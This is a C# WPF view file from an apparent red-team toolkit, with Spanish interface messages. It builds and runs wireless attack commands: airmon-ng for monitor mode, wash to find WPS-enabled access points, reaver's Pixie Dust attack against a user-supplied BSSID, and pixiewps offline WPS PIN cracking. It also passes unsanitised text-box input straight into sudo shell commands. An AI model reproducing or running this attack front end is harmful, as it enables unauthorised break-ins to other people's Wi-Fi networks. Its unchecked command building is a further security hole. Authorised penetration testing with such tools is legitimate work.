using System.Threading;
using System.Windows;
using System.Windows.Controls;

namespace RedTeamPro.Views
{
    public partial class PixieView : UserControl
    {
        private CancellationTokenSource? _cts;
        private string Iface   => string.IsNullOrWhiteSpace(TxtIface.Text)   ? "wlan0mon" : TxtIface.Text.Trim();
        private string Bssid   => TxtBssid.Text.Trim();
        private string Channel => TxtChannel.Text.Trim();

        public PixieView() => InitializeComponent();

        // ── Interface / Monitor ───────────────────────────────────────
        private async void BtnScanIface_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            AppendOut("[*] Interfaces:\n");
            await Run("iw dev 2>&1; iwconfig 2>&1");
            SetStatus("Done");
        }

        private async void BtnMonStart_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            var base_iface = Iface.EndsWith("mon") ? Iface[..^3] : Iface;
            AppendOut($"[CMD] sudo airmon-ng start {base_iface}\n");
            await Run($"sudo airmon-ng start {base_iface} 2>&1");
            SetStatus("Monitor mode enabled");
        }

        private async void BtnMonStop_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            await Run($"sudo airmon-ng stop {Iface} 2>&1");
            SetStatus("Monitor mode disabled");
        }

        // ── wash ─────────────────────────────────────────────────────
        private async void BtnWash_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            var cmd = $"sudo timeout 15 wash -i {Iface} 2>&1";
            AppendOut($"[CMD] {cmd}\n[*] Buscando APs con WPS (15s)...\n");
            SetStatus("wash scanning...");
            await Run(cmd);
            SetStatus("wash done");
        }

        // ── Reaver --pixie-dust ───────────────────────────────────────
        private async void BtnPixieDust_Click(object sender, RoutedEventArgs e)
        {
            if (string.IsNullOrEmpty(Bssid)) { AppendOut("[!] Introduce el BSSID del AP objetivo\n"); return; }

            _cts?.Cancel(); _cts = new CancellationTokenSource();

            var f = $"-i {Iface} -b {Bssid} --pixie-dust -vv";
            if (!string.IsNullOrEmpty(Channel)) f += $" -c {Channel}";

            var cmd = $"sudo reaver {f} 2>&1";
            AppendOut($"[CMD] {cmd}\n[*] Pixie Dust attack (offline WPS crack)...\n");
            SetStatus($"Pixie Dust → {Bssid}...");
            await Run(cmd);
            SetStatus("Pixie Dust done");
        }

        // ── Standalone pixiewps ───────────────────────────────────────
        private async void BtnPixiewps_Click(object sender, RoutedEventArgs e)
        {
            var pke    = TxtPKE.Text.Trim();
            var pkr    = TxtPKR.Text.Trim();
            var eh1    = TxtEHash1.Text.Trim();
            var eh2    = TxtEHash2.Text.Trim();
            var auth   = TxtAuthKey.Text.Trim();
            var enonce = TxtENonce.Text.Trim();

            if (string.IsNullOrEmpty(pke) || string.IsNullOrEmpty(eh1))
            {
                AppendOut("[!] PKE y E-Hash1 son obligatorios\n");
                return;
            }

            _cts?.Cancel(); _cts = new CancellationTokenSource();

            var f = $"-e {pke}";
            if (!string.IsNullOrEmpty(pkr))    f += $" -r {pkr}";
            if (!string.IsNullOrEmpty(eh1))    f += $" -s {eh1}";
            if (!string.IsNullOrEmpty(eh2))    f += $" -z {eh2}";
            if (!string.IsNullOrEmpty(auth))   f += $" -a {auth}";
            if (!string.IsNullOrEmpty(enonce)) f += $" -n {enonce}";

            var cmd = $"pixiewps {f} 2>&1";
            AppendOut($"[CMD] {cmd}\n");
            SetStatus("pixiewps running...");
            await Run(cmd);
            SetStatus("pixiewps done");
        }

        // ── Control ───────────────────────────────────────────────────
        private void BtnStop_Click(object sender, RoutedEventArgs e) { _cts?.Cancel(); SetStatus("Stopped"); }
        private void BtnClear_Click(object sender, RoutedEventArgs e) { TxtOutput.Text = ""; SetStatus("Ready"); }

        private async System.Threading.Tasks.Task Run(string cmd)
        {
            try   { await App.Tools.RunAsync(cmd, AppendLine, _cts!.Token); }
            catch (System.OperationCanceledException) { SetStatus("Cancelled"); }
        }

        private void SetStatus(string msg) => TxtStatus.Text = msg;
        private void AppendLine(string l) =>
            Dispatcher.BeginInvoke(() => { TxtOutput.Text += l + "\n"; TxtOutput.ScrollToEnd(); });
        private void AppendOut(string l) { TxtOutput.Text += l; TxtOutput.ScrollToEnd(); }
    }
}
